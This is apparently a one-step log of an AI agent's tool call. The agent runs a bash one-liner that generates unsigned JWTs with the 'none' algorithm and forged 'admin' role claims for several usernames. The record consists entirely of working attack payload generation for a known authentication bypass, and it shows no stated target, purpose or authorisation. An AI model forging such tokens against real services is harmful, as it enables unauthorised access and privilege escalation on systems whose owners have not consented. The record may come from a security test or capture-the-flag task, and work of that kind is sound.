# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"bash","directly_call_tool_params":{"command":"python3 -c \"import base64,json;b=lambda d: base64.urlsafe_b64encode(json.dumps(d,separators=(',',':')).encode()).decode().rstrip('=');h=b({'alg':'none','typ':'JWT'});\\nfor p in [{'username':'admin','role':'admin'},{'username':'user','role':'admin'},{'username':'admin','role':'user'}]: print(h+'.'+b(p)+'.')\"","timeout":30},"identifier":"gen_none_jwt"}
```

